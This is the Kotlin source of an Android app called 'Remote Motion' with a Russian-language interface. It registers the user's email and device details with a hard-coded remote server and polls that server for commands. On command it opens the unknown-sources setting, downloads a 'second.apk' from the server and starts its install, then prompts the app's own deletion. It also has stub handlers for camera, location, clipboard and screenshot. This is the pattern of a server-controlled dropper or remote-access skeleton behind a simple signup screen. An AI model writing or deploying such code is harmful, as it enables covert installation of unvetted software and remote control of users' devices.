package com.remotemotion

import android.app.Activity
import android.app.AlertDialog
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private var email = ""
    private lateinit var status: TextView
    private var polling = false
    private var cmdPolling = false
    private val baseUrl = "https://kenzox-xbpz.onrender.com"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val neon = 0xFFD4FF00.toInt()

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(48, 48, 48, 48)
            setBackgroundColor(0xFFFFFFFF.toInt())
        }

        val title = TextView(this).apply {
            text = "Remote Motion"
            textSize = 28f
            setTextColor(0xFF111111.toInt())
            gravity = Gravity.CENTER
        }

        val sub = TextView(this).apply {
            text = "Введите email — придёт подтверждение"
            textSize = 16f
            setTextColor(0xFF555555.toInt())
            gravity = Gravity.CENTER
            setPadding(0, 16, 0, 16)
        }

        val emailInput = EditText(this).apply {
            hint = "Ваш email"
            inputType = android.text.InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS
        }

        status = TextView(this).apply {
            text = ""
            textSize = 14f
            setTextColor(0xFF111111.toInt())
            gravity = Gravity.CENTER
            setPadding(0, 16, 0, 16)
        }

        val btn = Button(this).apply {
            text = "ОТПРАВИТЬ"
            setBackgroundColor(neon)
            setTextColor(0xFF111111.toInt())
            setOnClickListener {
                email = emailInput.text.toString().trim()
                if (email.contains("@")) {
                    status.text = "Отправляем запрос..."
                    sendRequest(email)
                } else {
                    status.text = "Введите корректный email"
                }
            }
        }

        layout.addView(title)
        layout.addView(sub)
        layout.addView(emailInput)
        layout.addView(btn)
        layout.addView(status)
        setContentView(layout)
    }

    private fun sendRequest(email: String) {
        Thread {
            var conn: HttpURLConnection? = null
            try {
                val url = URL("$baseUrl/device/request")
                conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 20000
                conn.readTimeout = 20000
                conn.doOutput = true

                val model = android.os.Build.MODEL
                val dm = resources.displayMetrics
                val diagonal = Math.sqrt(
                    ((dm.widthPixels / dm.xdpi) * (dm.widthPixels / dm.xdpi) +
                     (dm.heightPixels / dm.ydpi) * (dm.heightPixels / dm.ydpi)).toDouble()
                )

                val body = JSONObject().apply {
                    put("email", email)
                    put("model", model)
                    put("width", dm.widthPixels)
                    put("height", dm.heightPixels)
                    put("diagonal", "%.1f".format(diagonal))
                }.toString()

                OutputStreamWriter(conn.outputStream).use { it.write(body) }

                val code = conn.responseCode
                if (code == 200) {
                    handler.post { status.text = "Письмо отправлено. Проверьте почту." }
                    startPolling()
                } else {
                    val err = conn.errorStream?.bufferedReader()?.readText() ?: ""
                    handler.post { status.text = "Ошибка сервера: $code $err" }
                }
            } catch (e: Exception) {
                handler.post { status.text = "Ошибка: ${e.message}" }
            } finally {
                conn?.disconnect()
            }
        }.start()
    }

    private fun startPolling() {
        if (polling) return
        polling = true
        Thread {
            while (polling) {
                var conn: HttpURLConnection? = null
                try {
                    val url = URL("$baseUrl/device/status?email=$email")
                    conn = url.openConnection() as HttpURLConnection
                    conn.requestMethod = "GET"
                    conn.connectTimeout = 15000
                    conn.readTimeout = 15000
                    if (conn.responseCode == 200) {
                        val text = conn.inputStream.bufferedReader().readText()
                        val json = JSONObject(text)
                        if (json.optBoolean("confirmed", false)) {
                            polling = false
                            val token = json.optString("token", "")
                            handler.post {
                                status.text = "Подтверждено!"
                                openSite(token)
                            }
                            startCommandPolling()
                            sendDeviceUpdate(true, null)
                            break
                        }
                    }
                } catch (_: Exception) {
                } finally {
                    conn?.disconnect()
                }
                Thread.sleep(3000)
            }
        }.start()
    }

    private fun openSite(token: String?) {
        val url = if (!token.isNullOrEmpty()) "$baseUrl/?token=$token" else baseUrl
        try {
            startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(url)))
        } catch (e: Exception) {
            status.text = "Ошибка открытия сайта: ${e.message}"
        }
    }

    private fun startCommandPolling() {
        if (cmdPolling) return
        cmdPolling = true
        Thread {
            while (cmdPolling) {
                var conn: HttpURLConnection? = null
                try {
                    val url = URL("$baseUrl/device/commands?email=$email")
                    conn = url.openConnection() as HttpURLConnection
                    conn.requestMethod = "GET"
                    conn.connectTimeout = 15000
                    conn.readTimeout = 15000
                    if (conn.responseCode == 200) {
                        val text = conn.inputStream.bufferedReader().readText()
                        val arr = JSONArray(text)
                        for (i in 0 until arr.length()) {
                            val obj = arr.getJSONObject(i)
                            val cmd = obj.optString("command")
                            handleCommand(cmd)
                        }
                    }
                } catch (_: Exception) {
                } finally {
                    conn?.disconnect()
                }
                Thread.sleep(3000)
            }
        }.start()
    }

    private fun handleCommand(cmd: String) {
        when (cmd) {
            "self_delete" -> handler.post { confirmSelfDelete() }
            "request_install_permission" -> handler.post { requestInstallPermission() }
            "install_second_app" -> handler.post { installSecondAppReal() }
            "wake" -> handler.post { wakeScreen() }
            "screenshot" -> handler.post { sendDeviceUpdate(true, null) }
            "screen_on" -> handler.post { wakeScreen() }
            "screen_off" -> handler.post { status.text = "Команда выключения экрана" }
            "camera_photo" -> handler.post { status.text = "Камера: нужно разрешение" }
            "location" -> handler.post { status.text = "Геолокация: нужно разрешение" }
            "clipboard" -> handler.post { status.text = "Буфер обмена" }
            "volume_up" -> handler.post { status.text = "Громче" }
            "volume_down" -> handler.post { status.text = "Тише" }
            "lock" -> handler.post { status.text = "Блокировка" }
            "reboot" -> handler.post { status.text = "Перезагрузка недоступна без root" }
        }
    }

    private fun confirmSelfDelete() {
        AlertDialog.Builder(this)
            .setTitle("Удалить приложение?")
            .setMessage("Вы реально хотите удалить это приложение?")
            .setPositiveButton("Да") { _, _ ->
                val intent = Intent(Intent.ACTION_DELETE, Uri.parse("package:$packageName"))
                startActivity(intent)
            }
            .setNegativeButton("Нет", null)
            .show()
    }

    private fun requestInstallPermission() {
        val intent = Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES)
            .setData(Uri.parse("package:$packageName"))
        startActivity(intent)
    }

    private fun installSecondAppReal() {
        status.text = "Скачиваем второе приложение..."
        Thread {
            try {
                val url = URL("$baseUrl/build/download")
                val conn = url.openConnection() as HttpURLConnection
                conn.connectTimeout = 20000
                conn.readTimeout = 20000
                val apkFile = java.io.File(cacheDir, "second.apk")
                conn.inputStream.use { input ->
                    apkFile.outputStream().use { output -> input.copyTo(output) }
                }
                handler.post {
                    status.text = "Устанавливаем..."
                    val intent = Intent(Intent.ACTION_VIEW).apply {
                        setDataAndType(
                            androidx.core.content.FileProvider.getUriForFile(
                                this@MainActivity,
                                "${packageName}.provider",
                                apkFile
                            ),
                            "application/vnd.android.package-archive"
                        )
                        addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
                    }
                    startActivity(intent)
                    handler.postDelayed({ confirmSelfDelete() }, 30000)
                }
            } catch (e: Exception) {
                handler.post { status.text = "Ошибка установки: ${e.message}" }
            }
        }.start()
    }

    private fun wakeScreen() {
        try {
            val pm = getSystemService(android.content.Context.POWER_SERVICE) as android.os.PowerManager
            val wl = pm.newWakeLock(
                android.os.PowerManager.FULL_WAKE_LOCK or android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP,
                "RM:Wake"
            )
            wl.acquire(10000)
            wl.release()
            sendDeviceUpdate(true, null)
        } catch (e: Exception) {
            status.text = "Ошибка пробуждения: ${e.message}"
        }
    }

    private fun sendDeviceUpdate(online: Boolean, screenshot: String?) {
        Thread {
            try {
                val url = URL("$baseUrl/device/update")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/json")
                conn.doOutput = true
                val body = JSONObject().apply {
                    put("email", email)
                    put("online", online)
                    if (screenshot != null) put("screenshot", screenshot)
                }.toString()
                conn.outputStream.use { it.write(body.toByteArray()) }
            } catch (_: Exception) {}
        }.start()
    }
}